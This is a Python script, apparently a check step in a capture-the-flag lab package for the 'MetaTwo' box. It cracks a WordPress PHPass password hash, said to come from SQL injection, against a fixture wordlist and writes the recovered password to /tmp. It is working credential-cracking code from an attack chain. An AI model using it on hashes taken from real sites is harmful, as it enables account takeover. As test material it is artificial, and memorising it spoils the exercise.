#!/usr/bin/env python3
"""Offline PHPass dictionary check for the manager hash recovered through SQLi."""
import hashlib
import os
from pathlib import Path

ITOA64 = "./0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
hash_path = Path(os.getenv("METATWO_MANAGER_HASH_PATH", "/tmp/metatwo-manager.hash"))
wordlist = Path(__file__).resolve().parent / "fixtures" / "manager-candidates.txt"
output = Path("/tmp/metatwo-manager-password")

def encode64(data):
    encoded = []
    i = 0
    count = len(data)
    while i < count:
        value = data[i]
        i += 1
        encoded.append(ITOA64[value & 0x3f])
        if i < count:
            value |= data[i] << 8
        encoded.append(ITOA64[(value >> 6) & 0x3f])
        if i >= count:
            break
        i += 1
        if i < count:
            value |= data[i] << 16
        encoded.append(ITOA64[(value >> 12) & 0x3f])
        if i >= count:
            break
        i += 1
        encoded.append(ITOA64[(value >> 18) & 0x3f])
    return "".join(encoded)

def phpass(password, stored):
    if len(stored) != 34 or not stored.startswith("$P$"):
        return False
    setting = stored[:12]
    try:
        count_log2 = ITOA64.index(setting[3])
    except ValueError:
        return False
    if count_log2 < 7 or count_log2 > 30:
        return False
    salt = setting[4:12].encode("ascii")
    secret = password.encode("utf-8")
    digest = hashlib.md5(salt + secret).digest()
    for _ in range(1 << count_log2):
        digest = hashlib.md5(digest + secret).digest()
    return setting + encode64(digest) == stored

if not hash_path.is_file() or not wordlist.is_file():
    raise SystemExit("FAIL: SQLi hash or deterministic test wordlist missing")
stored_hash = hash_path.read_text(encoding="ascii").strip().splitlines()[0]
if not stored_hash.startswith("$P$"):
    raise SystemExit("FAIL: SQLi did not return a WordPress PHPass hash")

recovered = None
for candidate in wordlist.read_text(encoding="utf-8").splitlines():
    if candidate and phpass(candidate, stored_hash):
        recovered = candidate
        break
if recovered is None:
    raise SystemExit("FAIL: manager PHPass hash was not recovered by dictionary candidates")
output.write_text(recovered + "\n", encoding="utf-8")
output.chmod(0o600)
print("PASS: manager PHPass password recovered from SQLi-extracted hash")
